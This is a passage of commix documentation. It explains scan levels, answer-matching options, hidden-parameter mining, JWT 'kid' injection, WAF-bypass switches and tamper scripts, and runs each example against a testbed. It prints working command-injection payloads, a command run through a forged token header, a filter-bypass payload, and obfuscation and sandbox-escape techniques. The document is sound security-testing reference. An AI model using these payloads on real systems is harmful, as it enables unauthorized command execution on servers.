This option specifies the thoroughness level of the injection tests, ranging from `1` (light) to `3` (most thorough). Higher levels execute a larger number of payloads and perform more extensive checks, improving detection accuracy and reducing false negatives. However, increasing the level also extends the scan duration, so choose a balance between speed and comprehensiveness based on your testing needs.

**Levels:**
- `1`: Performs basic injection tests on URL parameters and POST data only. This level is faster and suitable for quick assessments or when minimizing requests.
- `2`: Includes all `Level 1` tests, plus injection testing in HTTP cookies. Additionally, `Level 2` runs an extensive suite of injection payloads to increase the likelihood of detecting more complex vulnerabilities.
- `3`: Includes all `Level 2` tests, plus injection testing in HTTP headers (such as `User-Agent`, `Referer`, etc.). `Level 3` also executes the most extensive and comprehensive set of payloads and techniques to uncover hidden or sophisticated injection points.

> [!NOTE]
> - Use higher levels when initial scans are inconclusive or to detect complex injection vectors.  

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --level=3 --technique=r
```

**PoC (`--technique=r` restricting the run to one technique so the request count below is meaningful on its own):** `addr` is a GET parameter, tested at every level, and it is the first one the run reaches - so it is confirmed and the run stops there before `--level=3` gets a chance to widen anything. The request count is the same as at the default level, `7`, either way:
```text
[info] Testing the results-based classic command injection technique, please wait.................. (done)
Identified the following injection point(s) with a total of 7 HTTP(S) requests:
```

> [!NOTE]
> - `--level` only costs more requests where it reaches further than the default does - a cookie at
>   `2`, a header at `3` - and only where nothing earlier in the sweep already answered first. The
>   `Referer`/`User-Agent` header examples above show the level actually mattering, at `207`
>   requests apiece.

### Say what a true answer looks like
Options: `--string=STR`, `--not-string=STR`, `--regexp=RE`, `--code=N`

These belong to the boolean-based technique, which reads its answer off the page rather than off the
clock. They are not required: by default commix calibrates the answer for itself, from two questions
whose answers it already knows. Give one of them where that reading is not enough.

| Option | A true answer is one where |
|--------|----------------------------|
| `--string=STR` | the response contains `STR` |
| `--not-string=STR` | the response does not contain `STR` |
| `--regexp=RE` | the response matches `RE` |
| `--code=N` | the response status is `N` |

> [!NOTE]
> - Only one of them at a time: each says what a true answer is, and two would disagree.
> - The response is its headers as well as its body, so an answer the application carries in a
>   `Set-Cookie`, a `Location` or any header of its own is as usable as one it renders.
> - `--regexp` is matched without regard to case, and `^` and `$` read the lines of the response
>   rather than the whole of it.
> - Anchor a `--string` to where the result is printed rather than to its words alone. A page that
>   explains itself carries those words in its prose as well, and a pattern matching those matches
>   every response - including the ones that answered no.
> - They apply to Unix-like and Windows targets alike, though the two answer differently: a Unix
>   target is asked a test that stops the script when it fails, and a Windows one a test that prints
>   a marker when it holds, cmd.exe handing no exit status back to a page that shows only what a
>   command printed.
> - The named answer is applied to every page, including one from something in front of the target
>   (an "unavailable" notice, a gateway error): `--string` reads it as false and `--code` as true where
>   it carries that status, so a byte can come back wrong without being marked. `--retry-on` names such a
>   page so the question is asked again.
> - Where the false answer comes back as an HTTP error status, `--code` needs that status in
>   `--ignore-code` as well (for example `--code=200 --ignore-code=500`).
> - See the **[techniques](https://github.com/commixproject/commix/wiki/Techniques)** page for what
>   the technique does with them.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/blind_exit_status.php?addr=127.0.0.1" --technique=b --string="<b>Host is up"
```

**PoC:** `blind_exit_status.php` is not in this image; run against `regular/GET/blind.php` (a genuine blind scenario, whose true answer reads `"...seems to be up and running!"`), commix calibrates its own string when none is given and reports exactly what it settled on - which is what a manually supplied `--string` stands in for:
```text
[warning] The response appears to reflect the target parameter value(s). Filtering reflected content.
[info] GET parameter 'addr' appears to be injectable via boolean-based blind command injection technique (with --string="The ip AVF  seems to be up and running!").
```

### Mine for hidden parameters
Switch: `--mine-params`

commix tests the parameters a target names. This switch looks for the ones it does not: names that appear nowhere in the page, the forms or the links, and that the application reads all the same. Debug switches left in, endpoints kept for an older client, parameters a framework accepts without advertising - none of them are reachable by reading the page, and any of them can be the one that reaches a shell.

Candidates are sent **25 to a request** and compared against a control page fetched with the same number of invented names, so a target that echoes any unknown parameter does not read as a hit. Only a batch that changes the page is taken apart, by halving it, until the name responsible is left. A list of about 140 candidates therefore costs around a dozen requests rather than 140.

What is found is added to the target and tested like any parameter the URL carried in the first place.

> [!NOTE]
> - The candidate list is `data/txt/common-parameters.txt`, ordered by how often the value behind a name is handed to a shell rather than by how common the name is.
> - Candidates are added to the query with the run's own `--param-del`, so a target that splits on `;` reads them.
> - Nothing is said where nothing is found.
> - With `--data`, every probe carries the body as given. Where the body is a form (`name=value` pairs), the names are tried in it first and those the target answers to are added to it; the query is tried after, for the rest. Other body formats (JSON, XML, multipart, GraphQL) are mined in the query only.

```bash
python commix.py --url="http://commix-testbed/scenarios/discovery/hidden_param.php" --mine-params
```

**PoC:** `discovery/hidden_param.php` is not in this image, so the mining pass was run against `classic.php` instead - the batched candidate requests run silently and, since `classic.php` accepts nothing beyond its documented `addr`, nothing is reported (matching the "nothing is said where nothing is found" rule):
```text
[info] Mining for parameters the target answers to but does not name.
```

### Mine for endpoints named in the scripts a page loads
Switch: `--mine-endpoints`

The crawler follows what a page links to. A single-page application links to nothing: its routes are written into the JavaScript it loads, and the crawler passes over `.js` on its way to the anchors. This switch reads those scripts and adds the endpoints they name to the crawl.

Used with `--crawl`, so that what is found is tested the way any other crawled target is.

> [!NOTE]
> - Bounded at 20 scripts per page and 1 MB of each.
> - Only endpoints on the target's own host are kept, and only scripts served from it are read, so this run's cookie and credentials are not sent to another one.

```bash
python commix.py --url="http://commix-testbed/scenarios/discovery/spa.php" --crawl=1 --mine-endpoints
```

### Audit the request's JSON Web Token
Switch: `--jwt`

A JSON Web Token carried in a request is a parameter like any other, and a few of its header fields are read by the target *before* anything has been authenticated. This switch finds the token the request already carries - looked for in the `GET`/`POST`/`Cookie` parameters first, then the HTTP headers - and reports what it declares.

Most of the report is answered offline, from the token as it stands. Two of the findings are not, and are answered by asking the target itself - and nothing is signed for either: a signature is made unusable, or dropped.

The target is first asked something that is not a token at all. Where it answers that exactly as it answers the real one, it is not reading the token, and nothing can be concluded from how it would answer a tampered one - so nothing is, and a warning says so. Where it does answer differently, two more questions are worth asking: does it take the same token back with a signature no key could have produced, and does it take one that declares itself unsigned? Either means the claims are being read without being checked.

The field worth the most to this tool is `kid`. It names *which key to verify with*, so the target resolves it before checking the signature it would verify - and where that lookup is built by concatenation, it is an injection sink reached on every request, which is exactly what commix goes on to test.

What is reported:

| Finding | Severity | What it means |
| --- | --- | --- |
| The target accepts a signature that cannot be valid | `critical` | It never reads the signature, so the claims are taken as read. |
| The target accepts an unsigned (`alg`:`none`) token | `critical` | The same, for a token that does not even claim to be signed. |
| `alg` is `none` and no signature | `critical` | The token's claims carry no signature to check them against. |
| Header carries `jku`, `x5u`, `jwk` or `x5c` | `high` | The key it is verified with is fetched from where the token says. |
| No `exp` claim | `high` | The token does not expire. |
| Asymmetric `alg` (`RS*`/`ES*`/`PS*`) | `info` | Worth checking the target does not also accept an HMAC one. |
| Header carries `kid` | `info` | A key lookup worth testing as an injection point. |

A finding read straight off the token is reported as `confirmed`; one that names something worth testing is reported as a `candidate`. The most severe come first, and only a real weakness is a warning.

#### The `kid` candidate is then tested

A `kid` named as worth testing is not left for you to wire up by hand. The parameter carrying the token is marked as carrying its `kid`, and from that point every technique the run would use goes at that one field - the token is rebuilt around each payload with its claims and its signature left exactly as they arrived.

Nothing is re-signed, and nothing needs to be: this reaches the sink precisely because the target resolves `kid` to find a key *before* it has checked the signature that key would verify. Against a target that verifies first, the rebuilt token is simply refused and the field is reported as the candidate it was.

The confirmation is commix's own - the field is reported as an injection point by the same machinery that reports any other parameter, and `--os-shell`, `--os-cmd` and the enumeration switches all work through it.

> [!NOTE]
> - Without this switch, a token in the request is still noticed - a single heuristic line names it and points here, said once per target.
> - The report runs before detection, which then carries on as it always does.

The testbed carries a scenario built around exactly this - [`jwt_kid.php`](https://github.com/commixproject/commix-testbed) issues a signed token whose `kid` names a key file, and resolves that name through a shell before the signature is checked:

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/jwt_kid.php" --cookie="session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6InByb2QucGVtIn0.eyJ1c2VyIjoiZ3Vlc3QifQ.sig" --level=2 --jwt --os-cmd="id"
```

**PoC (scenario `jwt_kid.php`):** the token the page issued is read out of the cookie, the target is asked what it makes of a tampered one, the `kid` is named as worth testing and then tested - and the command runs through that field. The cookie parameter needs `--level=2` to be reached at all, as any cookie does:
```text
[info] Found a JSON Web Token in the Cookie parameter (algorithm 'HS256').
[warning] JWT confirmed [critical]: the target accepts a token whose signature cannot be valid (its claims are taken as read, so any of them can be restated).
[warning] JWT confirmed [critical]: the target accepts an unsigned ('alg':'none') token (its claims are taken as read, so any of them can be restated).
[warning] JWT confirmed [high]: no 'exp' claim (the token does not expire).
[info] JWT candidate [info]: header carries 'kid' ('prod.pem') (a key lookup worth testing as an injection point).
[info] Testing the 'session' parameter as the token's 'kid' from here on.
[info] Cookie parameter 'session' appears to be injectable via results-based classic command injection technique.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - These two findings say what the target did with a tampered token, which is not the same as saying it was authenticated by one. A page that reads a token's fields without ever gating on them - `jwt_kid.php` is one - does genuinely accept any signature, and is reported as doing so.

The payload that confirmed it, decoded, is the token as it arrived with one field changed - `{"alg": "HS256", "typ": "JWT", "kid": "prod.pem;echo CIAKPA$((57+74))$(echo CIAKPA)CIAKPA;"}` - carrying the original claims and the original signature after it.

**PoC of a richer token (same switch):** `RS256`, a `jku`, a `kid` and no expiry:
```text
[info] Found a JSON Web Token in the Cookie parameter (algorithm 'RS256').
[warning] JWT confirmed [high]: header carries 'jku' (the key it is verified with is fetched from where the token says).
[warning] JWT confirmed [high]: no 'exp' claim (the token does not expire).
[info] JWT candidate [info]: asymmetric algorithm 'RS256' (worth checking the target does not also accept an HMAC one).
[info] JWT candidate [info]: header carries 'kid' ('keys/prod.pem') (a key lookup worth testing as an injection point).
```

**PoC without the switch (same request):** the token is still named, once, with the switch pointed at:
```text
[info] Heuristic (JWT) test shows that the request carries a JSON Web Token (re-run with the '--jwt' switch).
[info] JWT weakness (info): asymmetric algorithm 'RS256'.
[info] JWT weakness (high): header carries 'jku'.
[info] JWT weakness (info): header carries 'kid' ('keys/prod.pem').
[info] JWT weakness (high): no 'exp' claim.
```

### Skip the mathematic calculation during the detection phase
Switch: `--skip-calc`

To confirm that a payload really executed, commix asks the target to work out a random sum and print the answer between two markers - an answer only something that evaluated the expression can produce. On a Unix-like target that arithmetic is written as `$((5020+8180))`, and a shell metacharacter followed by arithmetic expansion is a shape web application firewalls match on. Where that is what gets the request blocked, this switch replaces the sum with a marker the target has to run a command to echo back, so the proof still requires execution but the arithmetic notation never leaves your machine.

It applies to the heuristic test, the results-based payloads, the code evaluation payloads, the false-positive re-check and the out-of-band proof.

> [!NOTE]
> - This is a payload-shape option, not a speed one. The number of requests is unchanged.
> - It cannot help where arithmetic is the technique itself rather than the proof: the time-based and tempfile-based payloads gate their delay on `sleep $((...))`, so a target that rejects arithmetic expansion outright is beyond the reach of those techniques whatever this switch is set to. [`--skip-subst`](#confirm-the-time-based-technique-with-a-plain-uncomputed-delay) is the switch for that case.
> - `--tamper=backticks` is worth trying alongside it, since it moves command substitution from `$(...)` to backticks.
> - On a Windows target the marker is echoed through `cmd /c`, as the heuristic's own proof is, so a Unix shell cannot answer the Windows check and have the target named Windows.

```bash 
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --skip-calc 
```

**PoC:** left unrestricted, all four techniques confirm;
only the results-based payload's proof marker changes, dropping the `$((...))` arithmetic for a fixed
string instead of a computed sum - boolean-based, time-based and file-based do not use this arithmetic
shape at all, so `--skip-calc` changes nothing for them:
```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo KJEBPF$(echo KJEBPF)KJEBPF;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;UUPM=$(echo FCVIEA);if [ ${#UUPM} -eq 6 ];then echo HGBNFJ;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;UUPM=$(echo NKJHZU);UUPM1=${#UUPM};sleep $((5*(6==$UUPM1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;UUPM=$(echo TJNWQH >/tmp/MMOFCF.txt);UUPM1=$(cat /tmp/MMOFCF.txt);if [ 6 -eq ${#UUPM1} ];then echo HGBNFJ;fi;
```

### Confirm the time-based technique with a plain, uncomputed delay
Switch: `--skip-subst`

Every technique's proof of execution nests a command substitution somewhere - results-based to tell
real execution from mere reflection, time-based to compute the delay it gates on, out-of-band to
compute the value it checks for in the interaction. A filter blocking both `$(...)` and a backtick at
once (not just arithmetic, the whole mechanism) defeats all of them, and no tamper script can route
around it: a tamper rewrites syntax, it does not invent a third command-substitution form POSIX shell
does not have.

`--skip-subst` gives the time-based technique a plain `sleep N` instead, with nothing computed at
all, and turns its false-positive check into an `if test COND` / `then sleep N` / `fi` block -
branching on a real exit status with nothing but the `test` builtin and a newline, where `[ COND ]`
followed by reading `$?` would need a `]` and a `$` that the same filter is just as likely to block.

> [!NOTE]
> - This proves the parameter is vulnerable; it does not read a command's output back. `--os-cmd`
>   under this switch fires the command for real - a `sleep` confirms the shell reached it - but
>   cannot retrieve what it printed, since that still needs `$(...)` for the character-by-character
>   comparison the retrieval is built on.
> - Only the separators that run what follows them whatever came before (`;`, a newline, `&`, and `|`,
>   a pipe running both of its sides) get the plain delay; `&&` and `||` still use the computed check,
>   since a plain `sleep` after them is not guaranteed to run at all. The false-positive check's `if test`
>   block is built for `;`, a newline and `&`; after `|` it still uses the computed check.
> - Combine with `--technique=t`, since results-based, boolean-based, file-based and out-of-band all
>   still depend on a working command substitution and fail cleanly under this kind of filter.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/rootme_filter_bypass.php" --data="ip=127.0.0.1" --technique=t --skip-subst
```

**PoC (recreating [Root-Me: Command injection - Filter
bypass](https://www.root-me.org/en/Challenges/Web-Server/Command-injection-Filter-bypass), whose
`preg_replace()` blacklist strips `\ $ | `` ; & < > ]` outright):**
```text
Identified the following injection point(s) with a total of 130 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\nsleep 5
[09:58:55] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

### Skip parameters with empty values during injection tests
Switch: `--skip-empty`

This option skips testing parameters that have empty values, which are generally less likely to be injectable. By focusing only on inputs containing data, it optimizes scan speed and improves accuracy.

> [!NOTE]
> - A parameter is treated as empty whether its value is absent or blank, including when it is the only parameter in the request.

```bash 
python commix.py --url="http://commix-testbed/scenarios/stateful/decoys.php?addr=127.0.0.1&fixed=anything&blank=" --skip-empty
```

**PoC:** the empty `blank` parameter is skipped by name,
and `addr` - the one of the three that actually reaches the shell - is confirmed injectable via all
four techniques:
```text
[warning] Skipped the GET parameter 'blank' from testing because you specified testing of only parameter(s) with non-empty value.
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Skip parameters that do not appear to be dynamic
Switch: `--skip-static`

A parameter whose value never changes the page it is sent to is unlikely to reach anything that runs it. This switch leaves such parameters untested.

> [!IMPORTANT]
> - The verdict comes from comparing whole pages, so on a page that is mostly layout a parameter that does reach a shell can still read as static. Where that is a risk, give `--text-only` alongside, which compares the text and leaves the markup out of it.
> - A parameter named with `-p` is tested whatever this switch concludes.
> - The bar a parameter has to clear is read off the target itself, not a fixed number: two identical
>   requests are compared first, and a parameter only reads as static where changing it moves the
>   page less than that pair already did on its own. Against a target whose response is never
>   byte-identical twice for reasons that have nothing to do with any parameter - a live `ping`'s
>   round-trip times are the case here - that comparison still holds, rather than quietly loosening
>   the bar to whatever the noisiest pair happened to show.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/decoys.php?addr=127.0.0.1&fixed=anything&blank=" --skip-static --text-only
```

**PoC (against `multiple_params.php`, whose every response re-runs
a real `ping`):** `addr` and `count` both read as dynamic - `count` is the one of the three that
actually reaches the shell, and is confirmed:

```text
[warning] Target URL content is not stable (i.e. content differs). Page comparison is based on a sequence matcher, with the parts that move on their own left out. If no dynamic nor injectable parameter is detected, or in case of junk results, give it a go with the switch '--text-only', name what a true answer shows with '--string', or, where the target answers with a page of its own at random, have that page asked again with '--retry-on'.
[info] Testing if GET parameter 'addr' is dynamic.
[info] GET parameter 'addr' appears to be dynamic.
[warning] GET parameter 'addr' does not seem to be injectable.
[info] Testing if GET parameter 'count' is dynamic.
[info] GET parameter 'count' appears to be dynamic.
[info] GET parameter 'count' appears to be injectable via results-based classic command injection technique.
```

### Compare pages by their titles
Switch: `--titles`

This switch compares pages by their title and nothing else. A page can carry a counter, a session id
and an advert and still be the same page, while its title is the one line naming what the target
decided to render - so where everything around it moves on its own, the title is what a true answer
and a false one can still be told apart by. A page with no title compares as nothing at all, which
is why this is worth giving only where the titles are known to differ between the two branches.

```bash
python commix.py --url="http://TARGET/search.php?q=1" --technique=b --titles
```

### Compare pages by their textual content
Switch: `--text-only`

This switch compares pages by the text they show, leaving out scripts, styles, comments and the tags around them. On a page that is mostly markup, what a command prints is a handful of characters against kilobytes of layout, and comparing the pages whole makes that difference too small to read.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --text-only
```

### Compare pages by their content length
Switch: `--lengths`

This switch bisects on how long the page is rather than on what it says - learned the same way the content-based comparison is, from the lengths of the two pages a known true/false question came back with during calibration. Cheaper to compare than full content, and still usable where content comparison cannot tell the two apart at all (a page masked identical either way still carries a different length).

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/blind.php?addr=127.0.0.1" --technique=b --lengths
```

**PoC:** the boolean-based technique confirmed on length alone:

```text
Identified the following injection point(s) with a total of 87 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;SHMQ=$(echo KJPGKM);[ ${#SHMQ} -eq 6 ];
```

### Retrieve the boolean-based page's length without its body
Switch: `--null-connection`

Past a minimum page size - settled once, from the page the boolean-based calibration itself already fetched - the `Content-Length` header is read back on its own, and the body is never downloaded at all. Every probe answers on length alone this way, the same comparison `--lengths` uses, but at a fraction of the bandwidth on a large page; a response with no `Content-Length` to read (a chunked one) is answered the ordinary way instead, body and all.

> [!IMPORTANT]
> - Compression is turned off for the duration of this one request - a compressed response's `Content-Length` names the size on the wire, not the size the calibration lengths were measured on, and the two would never compare to anything meaningful.
> - There is no body to look inside, so this switch is dropped where one of
>   [`--string`, `--not-string`, `--regexp`](https://github.com/commixproject/commix/wiki/Usage#say-what-a-true-answer-looks-like),
>   [`--text-only`](https://github.com/commixproject/commix/wiki/Usage#compare-pages-by-their-textual-content) or
>   [`--titles`](https://github.com/commixproject/commix/wiki/Usage#compare-pages-by-their-titles) is given as well,
>   and commix says which one it was dropped for. Both were given to tell a true answer from a false
>   one, and the one that can still be answered is the one kept.
> - [`--code`](https://github.com/commixproject/commix/wiki/Usage#say-what-a-true-answer-looks-like)
>   and [`--lengths`](https://github.com/commixproject/commix/wiki/Usage#compare-pages-by-their-content-length)
>   combine with it as they are: a status code and a length are both read off the header this switch
>   already fetches.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/blind.php?addr=127.0.0.1" --technique=b --null-connection
```

### Disable the statistical model for detecting the delay
Switch: `--disable-stats`

An answer that arrives late is ordinarily judged against a model of how long the target takes to answer when nothing is asked of it. This switch turns that model off, so that an answer is read against the delay the payload asked for and nothing else - and the requests that would have filled the model are not spent.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --technique=t --disable-stats
```

**PoC:** the usual `"requires a larger statistical model, please wait..."` warmup line - present on every other time-based run in this file - never appears here; the time-based test goes straight ahead:
```text
[info] Testing the time-based blind command injection technique, please wait...
[info] GET parameter 'addr' appears to be injectable via time-based blind command injection technique.
```

### Set max number of failed attempts
Option: `--failed-tries=NUM`

This option limits how many boundary combinations may fail to write the output file before the file-based technique stops trying the web server's document root and offers a temporary directory instead.

Left unset, the limit is the number of combinations there are to try, capped at 50. A set of boundaries small enough to get through is therefore gone through in full first: the combination that answers is as likely to be the last of them as any other, and stopping one short of it makes a perfectly writable document root look unwritable.

A value of less than one is refused on the command line: it would stop the search before its first turn, and what gets reported then is a document root that answered nothing rather than a limit that could never have been met.

```bash 
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --failed-tries=3 --technique=f
```

**PoC (`--technique=f` isolating the file-based technique
this option applies to):** the document root cannot be worked out from the target, so the [directory menu](https://github.com/commixproject/commix/wiki/Usage#set-web-server-document-root-directory-for-file-operations) is offered and `--batch` takes its default. The first common location is writable here, so the write succeeds well inside the three tries and the file-based point is confirmed rather than abandoned:
```text
[info] Testing the file-based blind command injection technique, please wait...
[warning] Unable to automatically retrieve the web server document root.
What do you want to use for the writable directory?
[1] Common location(s) ('/var/www/html/', '/var/www/localhost/public_html/', '/var/www/localhost/', ..., 10 total) (default)
[2] Custom location(s)
[3] Custom directory list file
[4] Brute force search
> 1
[info] Attempting to create a file in common location(s) for execution output.
Do you want to use a random file 'XORUEK.txt' to receive the execution output? [Y/n] Y
Do you want to use the URL 'http://localhost:8081/XORUEK.txt' to receive the execution output? [Y/n] Y
[info] Continue testing the file-based blind command injection technique, please wait... (done)
[info] GET parameter 'addr' appears to be injectable via file-based blind command injection technique.
Identified the following injection point(s) with a total of 11 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo XORUEK >/var/www/html/XORUEK.txt;
```

Where none of the directories tried can be written to, that is when the limit matters: the sweep stops after this many failures and offers a temporary directory instead, rather than working through every remaining boundary first.

### Run thorough tests only on positive heuristics
Switch: `--smart`

This option enables smart scanning mode, performing in-depth injection tests only when initial heuristic checks suggest a strong chance of vulnerability. It enhances scanning efficiency by reducing unnecessary tests on safe parameters, lowering false positives, and shortening overall scan time.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --smart
```

**PoC:** with the point already known from an earlier session, the resumed result is confirmed without repeating the full technique sweep:
```text
Resumed the following injection point(s) from stored session:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo TCZNCP$((38+20))$(echo TCZNCP)TCZNCP;
```

---

# Miscellaneous options

The miscellaneous options in commix provide additional control over the tool’s behavior and environment. They include settings for dependency management, output formatting, user interface modes, environment simulation, and operational controls such as logging and data management. These options enhance flexibility and usability, allowing users to tailor commix to different testing scenarios, environments, and user preferences beyond core injection functionalities.

### Use short mnemonics for options
Option: `-z MNEMONICS`

This option takes a comma separated list of mnemonics, each one standing for an option named by as
much of its name as it takes to tell it apart from every other. `-z "flu,bat,tec=rt"` therefore says
what `--flush-session --batch --technique="rt"` says. A mnemonic that names an option taking a value
carries it after an `=`; one that names a switch stands alone.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" -z "flu,bat,tec=rt"
```

A mnemonic that could be read as more than one option is read as the shortest of them, and commix
says which the others were, so a mnemonic meant for one of those can be lengthened until it names it
alone. A mnemonic spelled out in full always means that option, even where it is the prefix of
longer ones - `-z "skip"` is `--skip`, never `--skip-calc`.

```
[07:26:22] [warning] The mnemonic 'sk' names '--skip-heuristics', '--skip-urlencode', '--skip-xmlencode', '--skip', '--skip-technique', '--skip-calc', '--skip-subst', '--skip-empty', '--skip-static', '--skip-waf', and is read as '--skip'.
```

> [!NOTE]
> - A mnemonic naming no option at all ends the run rather than being passed over, as does one that
leaves out the value its option is given.
> - Commas separate one mnemonic from the next, so a value that contains one - a list of tamper
scripts, say - is given to its option spelled out instead.
> - What `-z` sets counts as the command line having spoken, so it overrides a profile loaded with
[`-c`](https://github.com/commixproject/commix/wiki/Usage#load-options-from-a-configuration-ini-file) in
the same way a spelled-out option does, and is not itself written to one by `--save`.

### Check for missing third-party dependencies
Switch: `--dependencies`

This switch reports every third-party library and tool commix can make use of, saying which of them
this host already has, and ends the run. Only `sqlite3` is needed by every run; each of the others
is named beside the option that needs it, so an absent one costs that option alone.

```bash
python commix.py --dependencies
```

```
[07:26:18] [info] Checking for third-party dependencies.
Third-party dependencies
========================

    Name                   Installed   Description
    ----                   ---------   -----------
    sqlite3                yes         Storing the injection points and commands of previous runs.
    readline               yes         TAB completion and command history in the shells.
    yaml                   yes         Reading an OpenAPI description written in YAML ('--openapi').
    git                    yes         Updating to the latest revision ('--update').
    metasploit-framework   no          Handing a session over to Metasploit ('--msf-path').

[07:26:18] [warning] Missing third-party dependency: 'metasploit-framework'.
```

> [!NOTE]
> - The `readline` row is named after whichever of `readline`, `gnureadline` and `pyreadline` is
providing TAB completion, and after the one this platform would install where none of them is.
> - To run anyway with a dependency missing, see
[`--ignore-dependencies`](https://github.com/commixproject/commix/wiki/Usage#ignore-all-required-third-party-dependencies).

### Ignore all required third-party dependencies
Switch: `--ignore-dependencies`

This option instructs commix to ignore all required third-party library dependencies. It is useful when running in environments with partial setups or where dependencies are managed manually, allowing the tool to operate despite missing or incomplete libraries. Use with caution, as skipping dependencies may lead to reduced functionality or unexpected errors.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ignore-dependencies
```

### Available tamper scripts

The scripts below ship with commix and can be selected with `--tamper`, individually or several at a
time. `--list-tampers` prints the same scripts, in alphabetical order rather than the groups used
here. On disk they sit under `src/tamper/` in the same
groups as the sections below, one folder per group - but `--tamper=` always takes the bare script
name regardless, never the folder it lives in (`--tamper=nashornexec`, not
`--tamper=eval.javascript.nashornexec`).

Each script declares what it is compatible with, and commix skips one that does not apply to the
target or the technique in use rather than producing a payload that cannot work. The **Applies to**
column below records those restrictions.

| Group | Count | Rewrites |
|---|---|---|
| Code injection | 11 | what an `--eval` language's own grammar produces - unevenly, five of them for PHP alone and none at all for Perl or PowerShell |
| Quoting | 12 | characters, so a command name, path or whole payload no longer looks the way a filter expects |
| Whitespace | 9 | the space between a command and its arguments |
| Obfuscation | 10 | the command itself - its name, its path, the order its characters come in |
| Timing | 3 | what the delay-based techniques wait with |
| Other | 1 | something other than the command - a request header |

#### Code injection

Each of these rewrites what the grammar for one `--eval` language itself produces, reaching a sink
that cannot run that output unchanged - never a shell, and skipped entirely for every other
language.

| Script | Applies to | Description |
|---|---|---|
| `phpconcat` | PHP code injection only | Runs the command through a PHP function named in concatenated pieces ('she'.'ll_e'.'xec'). |
| `phphexname` | PHP code injection only | Runs the command through a PHP function named in hex ("\x73\x68\x65\x6c\x6c\x5f\x65\x78\x65\x63"). |
| `phpnoletters` | PHP code injection only | Runs the payload with no ASCII letter in it, reaching PHP's own execution functions through a name built from octal escapes ("\143\141\154\154..."), for a filter that rejects any letter outright. |
| `phpnosymbols` | PHP code injection only | Rewrites the three places a PHP eval-sink payload still carries a digit, a quote or a semicolon, for a target rejecting all three at once (along with '$' and '_', which the payload never needed in the first place). |
| `phpregreplace` | PHP code injection only | Carries the payload through a replacement string, doubling the backslashes it is written with and writing a backslash in front of a dollar sign that stands before a digit, for a sink evaluated by `preg_replace()`'s `e` modifier - which fills in the backreferences the replacement is read as naming before it evaluates anything. |
| `phpserverheaders` | PHP code injection only, not time-related | Moves the function and the command out of the payload and into HTTP headers it reads back through `$_SERVER`. |
| `pybuiltinsescape` | Python code injection only | Reaches every bare builtin the payload calls - `__import__`, `open`, `len`, `ord`, `chr` and the rest - through the subclasses of `object`, for a sink evaluating Python with `{"__builtins__": {}}` rather than its real ones. |
| `pyhexname` | Python code injection only | Runs the command through a Python module and function named in hex ("\x6f\x73", "\x70\x6f\x70\x65\x6e"). |
| `basicobjectescape` | Ruby code injection only | Runs the whole payload with `Kernel` as `self` (`::Kernel.instance_eval{ ... }`), for a sink evaluating Ruby inside a `BasicObject` instance rather than a plain `eval()`. |
| `jsvmescape` | JavaScript code injection only | Reaches the payload's own `require()` through the constructor chain (`this.constructor.constructor("return process")()`), for a sink evaluating inside a Node `vm` sandbox rather than a plain `eval()`. |
| `nashornexec` | JavaScript code injection only | Rewrites the payload's own `require()` calls into a Java-interop shim, and its arrow function into an ECMAScript-5 equivalent, for a sink evaluating JavaScript through Java's Nashorn engine rather than Node. |
| `luadebugescape` | Lua code injection only | Reaches the payload's own `os`/`io` calls through `debug.getregistry()._LOADED`, for a sink evaluating Lua with a restricted environment that leaves them out of it. |

#### Quoting

Insert, wrap or re-encode characters so a command name, path or whole payload no longer appears the
way a filter's own signature expects it.

| Script | Applies to | Description |
|---|---|---|
| `doublequotes` | not eval | Adds double quotes (") between the characters in a given payload. |
| `ansiquote` | ANSI-C quoting, not eval | Rewrites the command names and paths in a given payload as ANSI-C quoted hex ($'\x63\x61\x74'). |
| `ansiquoteoctal` | ANSI-C quoting, not eval | Rewrites the command names and paths in a given payload as ANSI-C quoted octal ($'\143\141\164'), for a filter blocking every letter (including the 'x' `ansiquote`'s hex escapes need). |
| `backslashes` | POSIX shell, not eval | Adds back slashes (\) between the characters in a given payload. |
| `backticks` | POSIX shell, not `--interpreter` | Writes command substitution with backticks (&#96;) rather than `$()`, from the point the script is taken on - so every payload of the run carries it, the first one included. A backtick cannot hold another one, so the separators that nest a substitution rather than chain two commands (`&` and `&&`) keep their older, variable-based shape while this is in use. |
| `dollaratsigns` | POSIX shell, not eval | Adds dollar sign followed by an at-sign ($@) between the characters in a given payload. |
